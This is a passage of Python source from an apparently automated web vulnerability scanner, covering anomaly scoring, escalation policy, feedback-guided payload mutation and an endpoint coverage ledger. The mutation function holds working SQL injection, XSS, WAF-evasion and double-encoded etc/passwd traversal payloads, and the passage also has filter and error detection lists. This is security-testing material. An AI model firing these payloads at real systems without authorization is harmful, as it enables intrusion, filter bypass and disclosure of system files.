    findings: Optional[Sequence[Dict[str, Any]]] = None,
    leads_count: int = 0,
    observations_count: int = 0,
    tried_families: Optional[Iterable[Any]] = None,
) -> Dict[str, Any]:
    items = list(enriched or [])
    findings = list(findings or [])
    score = 0.0
    reasons: List[str] = []
    explained = 0
    unexplained = 0
    high_signal_count = 0
    filter_count = 0
    timing_count = 0
    anomalies = 0
    focused_unexplained = 0
    all_signals: List[str] = []
    base_len = abs(float(baseline.get("length") or 0.0))
    for h in items:
        if h.get("baseline_like") and not h.get("signals"):
            continue
        anomalies += 1
        sigs = list(h.get("signals") or [])
        for _s in sigs:
            if _s not in all_signals:
                all_signals.append(_s)
        local = 0.0
        focused = False
        if sigs:
            for s in sigs:
                local += 4.0 if (s in HIGH_PRECISION_SIGNALS or s.startswith("sql_error_signature") or s.startswith("possible_template_math_eval")) else 2.0
                high_signal_count += 1
            focused = True
            if "signals" not in reasons:
                reasons.append("signals")
        status = int(h.get("status") or 0)
        bstatus = int(h.get("baseline_status") or baseline.get("status") or 0)
        if status != bstatus:
            local += 2.0 if status >= 500 or status in (401, 403) else 1.0
            if 400 <= status < 500:
                focused = True
            if "status_change" not in reasons:
                reasons.append("status_change")
        if status in (400, 403, 406, 418, 429, 451) or any(
            k in str(h.get("body_snippet") or "").lower()
            for k in ("waf", "web application firewall", "request blocked", "forbidden", "not allowed", "mod_security", "cloudflare")
        ) and status != bstatus:
            local += 1.5
            filter_count += 1
            focused = True
            if "filter_behavior" not in reasons:
                reasons.append("filter_behavior")
        if h.get("reflected"):
            local += 1.0
            # Plain reflection (e.g. a search term echoed in JSON) is not by
            # itself a focused lead; active XSS context is a signal above.
            if "reflection" not in reasons:
                reasons.append("reflection")
        delta = abs(float(h.get("delta_length") or 0.0))
        if delta > 0:
            local += min(2.0, 0.6 * math.log10(1.0 + delta))
            if base_len <= 0 or delta <= max(2000.0, 4.0 * base_len):
                focused = True
            if "length_delta" not in reasons:
                reasons.append("length_delta")
        if h.get("shape_signature") and h.get("shape_changed"):
            local += 1.5
            if "shape_change" not in reasons:
                reasons.append("shape_change")
        if isinstance(h.get("duration_ms"), (int, float)) and isinstance(baseline.get("duration_ms"), (int, float)):
            td = float(h["duration_ms"]) - float(baseline.get("duration_ms"))
            if td > 750.0:
                local += 2.5
                timing_count += 1
                focused = True
                if "timing_delta" not in reasons:
                    reasons.append("timing_delta")
        score += min(local, 8.0)
        if _hit_explained(h, findings):
            explained += 1
        else:
            unexplained += 1
            if focused:
                focused_unexplained += 1
    if leads_count:
        score += min(2.0, 0.5 * leads_count)
        reasons.append("existing_leads")
    if observations_count:
        score += min(1.0, 0.25 * observations_count)
    level = "none" if anomalies == 0 else ("high" if score >= 10 else ("medium" if score >= 4 else "low"))
    triggers = signal_trigger_families(all_signals, reasons)
    follow_ups = plan_cross_category_follow_up(
        all_signals,
        reasons,
        tried_families=tried_families,
        limit=6,
    )
    return {
        "anomalies": anomalies,
        "score": round(score, 2),
        "level": level,
        "reasons": reasons,
        "high_signal_count": high_signal_count,
        "filter_behavior_count": filter_count,
        "timing_anomaly_count": timing_count,
        "explained_by_findings": explained,
        "unexplained_anomalies": unexplained,
        "focused_unexplained": focused_unexplained,
        "all_explained": anomalies > 0 and unexplained == 0,
        # Deep escalation is for focused ambiguous leads (filter/reflection/
        # timing/partial error), not diffuse high-volume soft diffs.
        "promising": bool(anomalies > 0 and focused_unexplained > 0 and score >= 2.0),
        "signal_families": triggers,
        "cross_category_follow_up": follow_ups,
        "curiosity_exhausted": bool(triggers) and not follow_ups,
    }


def decide_escalation(
    assessment: Dict[str, Any],
    new_confirmations: int = 0,
    mode: str = "auto",
) -> Dict[str, Any]:
    """Two-tier reasoning policy.

    Cheap is the default for every call. `deep_verify` is only requested for
    ambiguous/unexplained anomalies that produced no new confirmation in the
    cheap pass, or when the user explicitly requests deep reasoning.
    """
    mode = (mode or "auto").lower()
    if mode == "deep":
        return {"tier": "deep", "deep_verify": False, "reason": "forced_deep_mode"}
    if mode == "cheap":
        return {"tier": "cheap", "deep_verify": False, "reason": "forced_cheap_mode"}
    promising = bool(assessment.get("promising"))
    if promising and int(new_confirmations) == 0:
        return {
            "tier": "deep",
            "deep_verify": True,
            "reason": "ambiguous_anomaly_without_confirmation",
        }
    if assessment.get("all_explained") and int(new_confirmations) > 0:
        return {"tier": "cheap", "deep_verify": False, "reason": "cheap_pass_confirmed_anomaly"}
    return {"tier": "cheap", "deep_verify": False, "reason": "cheap_default"}


# ---------------------------------------------------------------------------
# 3. Feedback extraction + feedback-guided mutation
# ---------------------------------------------------------------------------
FILTER_BODY_MARKERS = (
    "web application firewall",
    "request blocked",
    "blocked by",
    "access denied",
    "forbidden",
    "not acceptable",
    "mod_security",
    "cloudflare",
    "incapsula",
    "akamai",
    "invalid input",
    "malicious",
)
ERROR_BODY_MARKERS = (
    "sqlite_error",
    "sql syntax",
    "syntax error",
    "stack trace",
    "exception",
    "traceback",
    "internal server error",
    "odbc",
    "sqlstate",
    "ora-",
)
TIME_BASED_RE = re.compile(
    r"(sleep\s*\(|benchmark\s*\(|pg_sleep\s*\(|waitfor\s+delay|dbms_lock\.sleep|heavy\s*query)",
    re.I,
)


def _reflection_context(body: str, payload: str) -> Optional[Dict[str, Any]]:
    if not body or not payload:
        return None
    variants = [payload, _decoded(payload)]
    for variant in variants:
        if not variant or len(variant) < 3:
            continue
        idx = body.find(variant)
        if idx < 0:
            idx = body.lower().find(variant.lower())
        if idx >= 0:
            before = body[max(0, idx - 40) : idx]
            after = body[idx + len(variant) : idx + len(variant) + 40]
            context_guess = "html_text"
            low_before = before.lower()
            if "<script" in low_before and "</script" not in low_before:
                context_guess = "script"
            elif re.search(r"=[\"']?$", before):
                quote_char = '"' if before.rstrip().endswith('"') else ("'" if before.rstrip().endswith("'") else "")
                context_guess = "attribute_double" if quote_char == '"' else ("attribute_single" if quote_char == "'" else "attribute")
            elif before.rstrip().endswith("<"):
                context_guess = "tag_name"
            return {
                "context": context_guess,
                "before": before[-40:],
                "after": after[:40],
            }
    return None


def extract_feedback(
    hits: Iterable[Dict[str, Any]],
    baseline: Optional[Dict[str, Any]] = None,
    limit: int = 8,
) -> List[Dict[str, Any]]:
    """Turn enriched hit diffs into compact structured feedback for mutation."""
    baseline = baseline or {}
    out: List[Dict[str, Any]] = []
    ordered = sorted(
        list(hits or []),
        key=lambda h: (bool(h.get("signals")), float(h.get("score") or 0.0)),
        reverse=True,
    )
    for h in ordered:
        if len(out) >= limit:
            break
        if h.get("baseline_like") and not h.get("signals") and not h.get("reflected"):
            continue
        payload = str(h.get("payload") or "")
        body = str(h.get("body_snippet") or "")
        low_body = body.lower()
        sigs = list(h.get("signals") or [])
        status = int(h.get("status") or 0)
        bstatus = int(h.get("baseline_status") or baseline.get("status") or 0)
        reflected = bool(h.get("reflected"))
        refl_ctx = _reflection_context(body, payload) if reflected else None
        filter_behavior = "none"
        filter_evidence = ""
        if status in (400, 403, 406, 418, 429, 451) or (
            status != bstatus and any(m in low_body for m in FILTER_BODY_MARKERS)
        ):
            filter_behavior = "rejected"
            filter_evidence = f"HTTP {status}" + (f" '{next((m for m in FILTER_BODY_MARKERS if m in low_body), '')}'" if any(m in low_body for m in FILTER_BODY_MARKERS) else "")
        elif reflected:
            # Was part of the payload transformed/encoded rather than reflected raw?
            dec = _decoded(payload)
            encoded_markers = (
                ("<", "&lt;") in (dec, body)
                or ("<", "\\u003c") in (dec, body)
                or ("'", "&#x27;") in (dec, body)
                or ("'", "&#39;") in (dec, body)
                or ('"', "&quot;") in (dec, body)
                or ("'", "&#039;") in (dec, body)
            )
            if reflected:
                filter_behavior = "encoded" if encoded_markers else "reflected"
                filter_evidence = "payload context transformed or encoded" if encoded_markers else "raw reflection context observed"
        elif body and ("&lt;" in low_body or "&#x27;" in low_body or "\\u003c" in low_body):
            if any(tok in _decoded(payload) for tok in ("<", "'", '"')):
                filter_behavior = "encoded"
                filter_evidence = "response contains HTML/unicode-encoded payload syntax"
        elif sigs and any(s.startswith("sql_error_signature") for s in sigs):
            filter_behavior = "error_echo"
            filter_evidence = next((s for s in sigs if s.startswith("sql_error_signature")), "")
        elif any(m in low_body for m in ERROR_BODY_MARKERS):
            filter_behavior = "error_echo"
            filter_evidence = "error/exception text in response"
        elif not h.get("baseline_like") and status == bstatus:
            filter_behavior = "diff"
            filter_evidence = f"length delta {h.get('delta_length')}"

        entry = {
            "payload": payload[:200],
            "category": str(h.get("category") or "generic")[:60],
            "technique": str(h.get("technique") or "")[:100],
            "status": status,
            "baseline_status": bstatus,
            "length": h.get("length"),
            "delta_length": h.get("delta_length"),
            "content_type": str(h.get("content_type") or "")[:50],
            "signals": sigs[:6],
            "reflected": reflected,
            "reflection_context": refl_ctx,
            "filter_behavior": filter_behavior,
            "filter_evidence": filter_evidence[:160],
            "shape_changed": bool(h.get("shape_changed")),
            "body_snippet": body[:180],
            "time_based_candidate": bool(TIME_BASED_RE.search(_decoded(payload))),
        }
        out.append(entry)
    return out


def feedback_for_brain(feedback: List[Dict[str, Any]], limit: int = 5) -> List[Dict[str, Any]]:
    """Compact bounded feedback for prompts (drops snippets)."""
    compact = []
    for f in feedback[:limit]:
        compact.append(
            {
                "payload": f.get("payload", "")[:120],
                "behavior": f.get("filter_behavior"),
                "evidence": f.get("filter_evidence", "")[:100],
                "status": f.get("status"),
                "delta": f.get("delta_length"),
                "signals": (f.get("signals") or [])[:3],
                "reflection": (f.get("reflection_context") or {}).get("context") if f.get("reflection_context") else None,
            }
        )
    return compact


def generate_feedback_mutations(
    feedback: List[Dict[str, Any]],
    count: int = 8,
    avoid: Optional[Iterable[str]] = None,
    url_position: bool = True,
) -> List[Dict[str, Any]]:
    """Deterministically mutate seed payloads against observed response signals."""
    if count <= 0:
        return []
    seen = set(str(x) for x in (avoid or []))
    out: List[Dict[str, Any]] = []
    enc_reserve = min(2, max(1, count // 4)) if feedback else 0
    hard_limit = max(0, count - enc_reserve)

    def add(payload: str, category: str, technique: str, reason: str, parent: str = "") -> None:
        if len(out) >= hard_limit:
            return
        p = _url_safe_payload(payload, url_position)
        if not p or p in seen:
            return
        seen.add(p)
        out.append(
            {
                "payload": p,
                "category": category or "generic",
                "technique": technique[:160],
                "rationale": f"feedback-guided mutation from {parent[:100]}: {reason}"[:300],
                "parent_payload": parent[:500],
                "mutation_reason": reason[:160],
                "mutation": "feedback_guided",
            }
        )

    for fb in feedback or []:
        if len(out) >= count:
            break
        parent = str(fb.get("payload") or "")
        cat = str(fb.get("category") or "generic")
        behavior = str(fb.get("filter_behavior") or "none")
        sig_blob = " ".join(fb.get("signals") or [])
        ctx = fb.get("reflection_context") or {}
        low_parent = _decoded(parent).lower()
        # SQL / error-echo feedback -> confirmations around the same quote context.
        if behavior == "error_echo" or "sql_error" in sig_blob or "sqlish" in low_parent or cat in ("sqli", "sql_injection"):
            add("'%20AND%201=2--", cat, "feedback mutation: boolean false branch", "error/sql signal observed", parent)
            add("'%20UNION%20SELECT%20NULL--", cat, "feedback mutation: union arity probe", "error/sql signal observed", parent)
            add("'%20ORDER%20BY%201--", cat, "feedback mutation: column order probe", "error/sql signal observed", parent)
            add("%2527%2520OR%25201%253D1--", cat, "feedback mutation: double-encoded quote tautology", "error/sql signal observed", parent)
            add("';SELECT%20sleep(1)--", cat, "feedback mutation: timing oracle confirmation", "error/sql signal observed", parent)
        if behavior == "rejected":
            # Filter-evasion mutations from the actual rejection behavior.
            add("%27%20OR%20%271%27%3D%271", cat, "feedback mutation: filter evasion quote/operator split", "request rejected by filter", parent)
            add("'%09OR%091=1--", cat, "feedback mutation: tab-separated keywords", "request rejected by filter", parent)
            add("'/*!50000OR*/1=1--", cat, "feedback mutation: versioned comment keyword", "request rejected by filter", parent)
            add("%253Csvg%252Fonload%253Dalert(1)%253E", cat, "feedback mutation: double-encoded tag", "request rejected by filter", parent)
            add("%252e%252e%252f%252e%252e%252fetc%252fpasswd", cat, "feedback mutation: double-encoded traversal", "request rejected by filter", parent)
        elif behavior == "encoded":
            add("%2527%2520OR%25201%253D1--", cat, "feedback mutation: double URL-encode breakout chars", "payload transformed/encoded by filter", parent)
            add("%253Csvg%252Fonload%253Dconfirm(1)%253E", cat, "feedback mutation: double-encoded SVG handler", "payload transformed/encoded by filter", parent)
            add("'%20%2F%2A%21OR%2A%2F%201%3D1--", cat, "feedback mutation: comment-split operator", "payload transformed/encoded by filter", parent)
        if fb.get("reflected"):
            context = str(ctx.get("context") or "html_text")
            if context in ("attribute_double", "attribute_single"):
                q = '"' if context == "attribute_double" else "'"
                add(f"{q}%20autofocus%20onfocus%3Dalert(1)%20x%3D{q}", cat if cat != "generic" else "xss", "feedback mutation: attribute breakout handler", f"reflection in {context}", parent)
            elif context == "script":
                add("'%3Balert(1)%2F%2F", cat if cat != "generic" else "xss", "feedback mutation: script-context breakout", "reflection in script context", parent)
            elif context == "tag_name":
                add("onload%3Dalert(1)%20src%3Dx", cat if cat != "generic" else "xss", "feedback mutation: tag attribute injection", "reflection inside tag context", parent)
            else:
                add("%3Csvg%2Fonload%3Dconfirm(1)%3E", cat if cat != "generic" else "xss", "feedback mutation: html-context svg handler", "reflection in html context", parent)
        if fb.get("time_based_candidate"):
            add(re.sub(r"sleep\s*\(\s*\d+\s*\)", "sleep(1)", _decoded(parent), flags=re.I), cat, "feedback mutation: reduced time oracle control", "time-based candidate needs control sample", parent)
        if behavior == "diff" or not out:
            add(parent + "%20%2F%2Aprobe%2A%2F", cat, "feedback mutation: inline comment suffix", "differential response without signal", parent)
            if "%" in parent:
                add(parent.replace("%", "%25"), cat, "feedback mutation: double-percent re-encoding", "differential response without signal", parent)
    if feedback and len(out) < count:
        try:
            enc_muts = encoding_variants_for_feedback(
                feedback,
                count=count - len(out),
                avoid=seen,
                url_position=url_position,
            )
        except Exception:
            enc_muts = []
        for variant in enc_muts:
            if len(out) >= count:
                break
            p = _url_safe_payload(str(variant.get("payload") or ""), url_position)
            if not p or p in seen:
                continue
            seen.add(p)
            rec = dict(variant)
            rec["payload"] = p
            rec.setdefault("mutation", "feedback_guided")
            rec.setdefault("mutation_reason", "feedback-guided encoding variant")
            rec.setdefault("rationale", f"feedback-guided encoding mutation from {str(rec.get('parent_payload') or '')[:100]}")
            out.append(rec)
    return out[:count]


# ---------------------------------------------------------------------------
# 4. Stateful session graph
# ---------------------------------------------------------------------------
ID_PATTERNS = [
    re.compile(r'"(?:id|userId|user_id|basketId|basket_id|productId|product_id|orderId|order_id)"\s*:\s*(\d{1,12})', re.I),
    re.compile(r"/(?:rest|api|v\d)/(?:[A-Za-z0-9_-]+/){1,3}(\d{1,12})(?:[/?#]|$)"),
]
URL_RE = re.compile(r"https?://[^\s\"'<>]{4,200}")


def _extract_resources(text: str, base_url: str, limit: int = 20) -> List[Dict[str, Any]]:
    if not text:
        return []
    host = urlparse(base_url).netloc
    found: List[Dict[str, Any]] = []
    seen: set = set()
    for m in URL_RE.finditer(text):
        url = m.group(0).rstrip(").,;")
        parsed = urlparse(url)
        if parsed.netloc and parsed.netloc == host:
            key = ("url", url)
            if key not in seen:
                seen.add(key)
                found.append({"kind": "url", "value": url[:240]})
    for rx in ID_PATTERNS:
        for m in rx.finditer(text):
            val = m.group(1)
            key = ("id", val)
            if key not in seen:
                seen.add(key)
                found.append({"kind": "id", "value": val})
    return found[:limit]


# ---------------------------------------------------------------------------
# v7 #3: Active Coverage Ledger (persistent, gap-intent generator)
# ---------------------------------------------------------------------------
import datetime as _dt


def _utcnow_iso() -> str:
    return _dt.datetime.now(_dt.timezone.utc).isoformat()


def _cov_endpoint_key(method: str, url: str, path: str = "") -> str:
    method = str(method or "GET").upper()
    if not path:
        try:
            path = urlparse(str(url or "")).path or "/"
        except Exception:
            path = str(url or "/")
    try:
        host = urlparse(str(url or "")).netloc
    except Exception:
        host = ""
    if host:
        return f"{method} {host}{path or '/'}"
    return f"{method} {path or '/'}"


def _cov_url_path(url: str) -> str:
    try:
        p = urlparse(str(url or ""))
        return p.path or "/"
    except Exception:
        return "/"


class CoverageLedger:
    """Persistent coverage ledger for endpoints/parameters/headers/cookies,
    test categories, authentication contexts, execution and verification state.

    Its gap list is converted into planner/task-engine intents by
    ``generate_gap_tasks`` so coverage actively drives task selection without
    introducing a separate scheduler.
    """

    def __init__(self, path: Optional[str] = None, *, target: str = "", scope_origins: Optional[Sequence[str]] = None) -> None:
        self.path = path
        self.target = target
        self.scope_origins = list(scope_origins or [])
        self.data: Dict[str, Any] = {
            "schema_version": 1,
            "kind": "zipia_coverage_ledger",
            "target": target,
            "created_at": _utcnow_iso(),
            "updated_at": _utcnow_iso(),
            "endpoints": {},
            "parameters": {},
            "headers": {},
            "cookies": {},
            "categories": {},
            "auth_contexts": {},
            "history": [],
        }
        if path and os.path.exists(path):
            self.load()

    # -- internal helpers -------------------------------------------------
    def _touch(self) -> None:
        self.data["updated_at"] = _utcnow_iso()

    def _history(self, entry: Dict[str, Any]) -> None:
        hist = self.data.setdefault("history", [])
        hist.append({"at": _utcnow_iso(), **entry})
        if len(hist) > 600:
            self.data["history"] = hist[-600:]

    def _ensure_endpoint(
        self,
        *,
        method: str = "GET",
        url: str = "",
        path: str = "",
        endpoint: Optional[Any] = None,
        source: str = "",
        risk_score: int = 0,
    ) -> Dict[str, Any]:
        if isinstance(endpoint, Mapping):
            method = str(endpoint.get("method") or method or "GET")
            url = str(endpoint.get("url") or url or "")
            path = str(endpoint.get("path") or path or _cov_url_path(url))
        elif endpoint and not url:
            text = str(endpoint)
            if " " in text and text.split(" ", 1)[0].isupper():
                meth, rest = text.split(" ", 1)
                method, url = meth, rest if "://" in rest else ""
                path = path or _cov_url_path(rest)
            else:
                url = text
        path = path or _cov_url_path(url)
        key = _cov_endpoint_key(method, url, path)
        endpoints = self.data.setdefault("endpoints", {})
        entry = endpoints.get(key)
        if entry is None:
            entry = {
                "key": key,
                "method": str(method or "GET").upper(),
                "url": url,
                "path": path,
                "sources": [],
                "risk_score": int(risk_score or 0),
                "execution_status": "mapped" if (url or path) else "not_tested",
                "verification_status": "unverified",
                "attempts": 0,
                "signals": [],
                "categories": {},
                "params": [],
                "created_at": _utcnow_iso(),
                "last_executed_at": None,
                "last_verified_at": None,
            }
            endpoints[key] = entry
        if source and source not in entry["sources"]:
            entry["sources"].append(source)
        if url and not entry.get("url"):
            entry["url"] = url
        if path and (not entry.get("path") or entry.get("path") == "/"):
            entry["path"] = path
        if risk_score:
            entry["risk_score"] = max(int(entry.get("risk_score") or 0), int(risk_score))
        return entry

    def _ensure_param(
        self,
        ep: Dict[str, Any],
        *,
        name: str,
        location: str = "query",
        source: str = "",
        tags: Optional[Sequence[str]] = None,
    ) -> Dict[str, Any]:
        name = str(name or "")[:120]
        location = str(location or "query").lower()
        key = f"{ep['key']}|{location}:{name}"
        params = self.data.setdefault("parameters", {})
        entry = params.get(key)
        if entry is None:
            entry = {
                "key": key,
                "endpoint_key": ep["key"],
                "endpoint": ep.get("path") or ep.get("url") or "",
                "method": ep.get("method") or "GET",
                "url": ep.get("url") or "",
                "name": name,
                "location": location,
                "source": source,
                "tags": list(tags or [])[:12],
                "execution_status": "mapped",
                "verification_status": "unverified",
                "attempts": 0,
                "signals": [],
                "categories": {},
                "desired_categories": self._desired_categories(tags or [], name, location),
                "created_at": _utcnow_iso(),
                "last_executed_at": None,
                "last_verified_at": None,
            }
            params[key] = entry
        else:
            for tag in tags or []:
                if tag not in entry.setdefault("tags", []):
                    entry["tags"].append(tag)
            entry["desired_categories"] = sorted(
                set(entry.get("desired_categories") or []) | set(self._desired_categories(tags or [], name, location))
            )
        if name and name not in ep.setdefault("params", []):
            ep["params"].append(name)
        return entry

    @staticmethod
    def _desired_categories(tags: Sequence[str], name: str, location: str) -> List[str]:
        tagset = {str(t).lower() for t in tags or []}
        out: List[str] = []
        if tagset & {"injection-candidate", "search"} or name.lower() in ("q", "query", "search", "id", "filter", "sort"):
            out += ["sqli", "xss", "ssti"]
        if tagset & {"sqli-candidate"}:
            out.append("sqli")
        if tagset & {"xss-candidate"}:
            out.append("xss")
        if tagset & {"lfi-candidate", "path-parameter"}:
            out.append("lfi")
        if tagset & {"bola-candidate", "object-id", "auth-required"} or location in ("path", "cookie"):
            out.append("authz")
        if tagset & {"ssrf-candidate"}:
            out.append("ssrf")
        if tagset & {"header-injection-candidate"} or location == "header":
            out.append("crlf")
        if not out:
            out.append("generic")
        return sorted(set(out))

    # -- recording --------------------------------------------------------
    def record_auth_context(self, name: str, *, authenticated: bool = False, required: bool = False, status: str = "available") -> Dict[str, Any]:
        key = str(name or "anonymous").lower()
        ctxs = self.data.setdefault("auth_contexts", {})
        entry = ctxs.get(key)
        if entry is None:
            entry = {
                "name": key,
                "authenticated": bool(authenticated),
                "required": bool(required),
                "status": status,
                "executions": 0,
                "verified": 0,
                "categories": {},
                "endpoints": [],
            }
            ctxs[key] = entry
        else:
            entry["authenticated"] = bool(entry.get("authenticated") or authenticated)
            entry["required"] = bool(entry.get("required") or required)
            if status:
                entry["status"] = status
        return entry

    def record_mapping(self, surface_map: Optional[Mapping[str, Any]], *, auth_contexts: Optional[Sequence[Any]] = None) -> None:
        sm = surface_map if isinstance(surface_map, Mapping) else {}
        if sm.get("origin") and not self.scope_origins:
            self.scope_origins = [str(sm.get("origin"))]
        for ep_raw in sm.get("endpoints") or []:
            if not isinstance(ep_raw, Mapping):
                continue
            ep = self._ensure_endpoint(
                endpoint=ep_raw,
                source=str((ep_raw.get("sources") or [""])[0]),
                risk_score=int(ep_raw.get("risk_score") or 0),
            )
            if "status" in ep_raw:
                ep["status"] = ep_raw.get("status")
                st_val = ep_raw.get("status")
                ep["reachable"] = bool(st_val not in (None, 0, 404, 410))
            if "reachable" in ep_raw:
                ep["reachable"] = bool(ep_raw.get("reachable"))
            if isinstance(ep_raw.get("form_fields"), list):
                ep["form_fields"] = copy.deepcopy(ep_raw.get("form_fields"))
            if isinstance(ep_raw.get("extra_headers"), dict):
                ep["extra_headers"] = copy.deepcopy(ep_raw.get("extra_headers"))
            for p in ep_raw.get("params") or []:
                if not isinstance(p, Mapping) or not p.get("name"):
                    continue
                param = self._ensure_param(
                    ep,
                    name=str(p.get("name")),
                    location=str(p.get("location") or "query"),
                    source=str(p.get("source") or ""),
                    tags=p.get("tags") or [],
                )
                if param["location"] == "cookie":
                    self._ensure_cookie(param["name"])
                if param["location"] == "header":
                    self._ensure_header(param["name"], direction="request")
            for hname in ep_raw.get("request_headers") or []:
                self._ensure_header(str(hname), direction="request")
            for hname in ep_raw.get("response_headers") or []:
                self._ensure_header(str(hname), direction="response")
        for h in sm.get("custom_headers") or []:
            if isinstance(h, Mapping) and h.get("name"):
                self._ensure_header(str(h.get("name")), direction=str(h.get("direction") or "request"))
        self.record_auth_context("anonymous", authenticated=False, required=False)
        for ident in auth_contexts or []:
            if isinstance(ident, Mapping):
                name = str(ident.get("name") or "primary")
                self.record_auth_context(
                    name,
                    authenticated=bool(ident.get("authenticated")),
                    required=bool(ident.get("required", True)),
                )
            elif ident:
                self.record_auth_context(str(ident), authenticated=str(ident).lower() != "anonymous", required=True)
        self._touch()
        self.save()

    def _ensure_header(self, name: str, *, direction: str = "request") -> Dict[str, Any]:
        key = str(name or "").strip().lower()
        headers = self.data.setdefault("headers", {})
        entry = headers.get(key)
        if entry is None:
            entry = {
                "name": str(name)[:120],
                "direction": direction,
                "execution_status": "mapped",
                "tested": False,
                "attempts": 0,
                "categories": {},
            }
            headers[key] = entry
        return entry

    def _ensure_cookie(self, name: str) -> Dict[str, Any]:
        key = str(name or "").strip().lower()
        cookies = self.data.setdefault("cookies", {})
        entry = cookies.get(key)
        if entry is None:
            entry = {
                "name": str(name)[:120],
                "execution_status": "mapped",
                "tested": False,
                "attempts": 0,
                "categories": {},
            }
            cookies[key] = entry
        return entry

    def record_execution(
        self,
        *,
        endpoint: Optional[Any] = None,
        method: str = "GET",
        url: str = "",
        path: str = "",
        param: Optional[str] = None,
        location: str = "query",
        category: str = "",
        auth_context: str = "anonymous",
        status: str = "executed",
        signals: Optional[Sequence[Any]] = None,
        request_url: str = "",
        count: int = 1,
    ) -> Dict[str, Any]:
        ep = self._ensure_endpoint(method=method, url=url or request_url, path=path, endpoint=endpoint)
        sig_list = [str(s) for s in (signals or []) if s]
        ep["execution_status"] = status or "executed"
        ep["attempts"] = int(ep.get("attempts") or 0) + max(1, int(count or 1))
        ep["last_executed_at"] = _utcnow_iso()
        for sig in sig_list:
            if sig not in ep.setdefault("signals", []):
                ep["signals"].append(sig[:160])
        if sig_list:
            ep["verification_status"] = "observed"
        cat = str(category or "generic").strip().lower()
        cat_entry = self.data.setdefault("categories", {}).setdefault(
            cat, {"name": cat, "status": "unverified", "executions": 0, "verified": 0, "endpoints": [], "parameters": []}
        )
        cat_entry["executions"] = int(cat_entry.get("executions") or 0) + max(1, int(count or 1))
        if ep["key"] not in cat_entry["endpoints"]:
            cat_entry["endpoints"].append(ep["key"])
        ep_cat = ep.setdefault("categories", {}).setdefault(cat, {"status": "executed", "attempts": 0, "signals": 0})
        ep_cat["attempts"] = int(ep_cat.get("attempts") or 0) + max(1, int(count or 1))
        ep_cat["status"] = status or "executed"
        if sig_list:
            ep_cat["signals"] = int(ep_cat.get("signals") or 0) + len(sig_list)
        param_entry: Optional[Dict[str, Any]] = None
        if param:
            param_entry = self._ensure_param(ep, name=str(param), location=str(location or "query"))
            param_entry["execution_status"] = status or "executed"
            param_entry["attempts"] = int(param_entry.get("attempts") or 0) + max(1, int(count or 1))
            param_entry["last_executed_at"] = _utcnow_iso()
            if sig_list:
                param_entry["verification_status"] = "observed"
                for sig in sig_list:
                    if sig not in param_entry.setdefault("signals", []):
                        param_entry["signals"].append(sig[:160])
            pcat = param_entry.setdefault("categories", {}).setdefault(cat, {"status": "executed", "attempts": 0, "signals": 0})
            pcat["attempts"] = int(pcat.get("attempts") or 0) + max(1, int(count or 1))
            pcat["status"] = status or "executed"
            if sig_list:
                pcat["signals"] = int(pcat.get("signals") or 0) + len(sig_list)
            pkey = param_entry["key"]
            if pkey not in cat_entry["parameters"] and len(cat_entry["parameters"]) < 200:
                cat_entry["parameters"].append(pkey)
            if param_entry["location"] == "cookie":
                ck = self._ensure_cookie(param_entry["name"])
                ck["tested"] = True
                ck["execution_status"] = "executed"
                ck["attempts"] = int(ck.get("attempts") or 0) + 1
            elif param_entry["location"] == "header":
                hd = self._ensure_header(param_entry["name"], direction="request")
                hd["tested"] = True
                hd["execution_status"] = "executed"
                hd["attempts"] = int(hd.get("attempts") or 0) + 1
                hd.setdefault("categories", {})[cat] = {"status": "executed", "attempts": int((hd.get("categories", {}).get(cat) or {}).get("attempts") or 0) + 1}
        ctx_key = str(auth_context or "anonymous").lower()
        ctx = self.record_auth_context(ctx_key, authenticated=ctx_key != "anonymous")
        ctx["executions"] = int(ctx.get("executions") or 0) + max(1, int(count or 1))
        if ep["key"] not in ctx.setdefault("endpoints", []) and len(ctx["endpoints"]) < 200:
            ctx["endpoints"].append(ep["key"])
        ctx.setdefault("categories", {})[cat] = int((ctx.get("categories", {}).get(cat) or 0) + 1)
        if cat_entry["status"] == "unverified":
            cat_entry["status"] = "tested"
        self._history(
            {
                "event": "execution",
                "endpoint": ep["key"],
                "param": param,
                "location": location if param else "",
                "category": cat,
                "auth_context": ctx_key,
                "status": status,
                "signals": sig_list[:6],
            }
        )
        self._touch()
        self.save()
        return {"endpoint": ep, "parameter": param_entry, "category": cat_entry, "auth_context": ctx}

    def record_execution_from_hit(self, hit: Mapping[str, Any]) -> Dict[str, Any]:
        h = hit if isinstance(hit, Mapping) else {}
        url = str(h.get("url") or "")
        endpoint_label = str(h.get("endpoint") or h.get("target_label") or "")
        method = str(h.get("target_method") or "GET")
        if not url and endpoint_label.startswith(("http://", "https://")):
            url = endpoint_label
        param = h.get("param") or h.get("parameter")
        if isinstance(param, (list, tuple)):
            param = None
        return self.record_execution(
            endpoint=endpoint_label or None,
            method=method,
            url=url,
            path=str(h.get("path") or ""),
            param=str(param) if param else None,
            location=str(h.get("target_location") or h.get("location") or "query"),
            category=str(h.get("category") or "generic"),
            auth_context=str(h.get("identity") or h.get("auth_context") or "anonymous"),
            signals=h.get("signals") or [],
        )

    def record_verification(
        self,
        *,
        verified: bool = True,
        endpoint: Optional[Any] = None,
        method: str = "GET",
        url: str = "",
        path: str = "",
        param: Optional[str] = None,
        location: str = "query",
        category: str = "",
        auth_context: str = "anonymous",
        promotion_tier: str = "",
        outcome: str = "",
        finding: Optional[Mapping[str, Any]] = None,
    ) -> Dict[str, Any]:
        if isinstance(finding, Mapping):
            category = category or str(finding.get("category") or "generic")
            auth_context = auth_context or str(finding.get("identity") or "anonymous")
            verified = bool(finding.get("verified", verified))
            promotion_tier = promotion_tier or str(finding.get("promotion_tier") or "")
            if not url:
                url = _finding_request_url(finding)
            if not endpoint:
                endpoint = url
        ep = self._ensure_endpoint(method=method, url=url, path=path, endpoint=endpoint)
        status = "verified" if verified else "needs_verification"
        ep["verification_status"] = status
        if verified:
            ep["last_verified_at"] = _utcnow_iso()
        cat = str(category or "generic").strip().lower()
        cat_entry = self.data.setdefault("categories", {}).setdefault(
            cat, {"name": cat, "status": "unverified", "executions": 0, "verified": 0, "endpoints": [], "parameters": []}
        )
        if verified:
            cat_entry["verified"] = int(cat_entry.get("verified") or 0) + 1
            cat_entry["status"] = "verified"
        ep.setdefault("categories", {}).setdefault(cat, {"status": "executed", "attempts": 0, "signals": 0})["status"] = status
        if param:
            param_entry = self._ensure_param(ep, name=str(param), location=str(location or "query"))
            param_entry["verification_status"] = status
            if verified:
                param_entry["last_verified_at"] = _utcnow_iso()
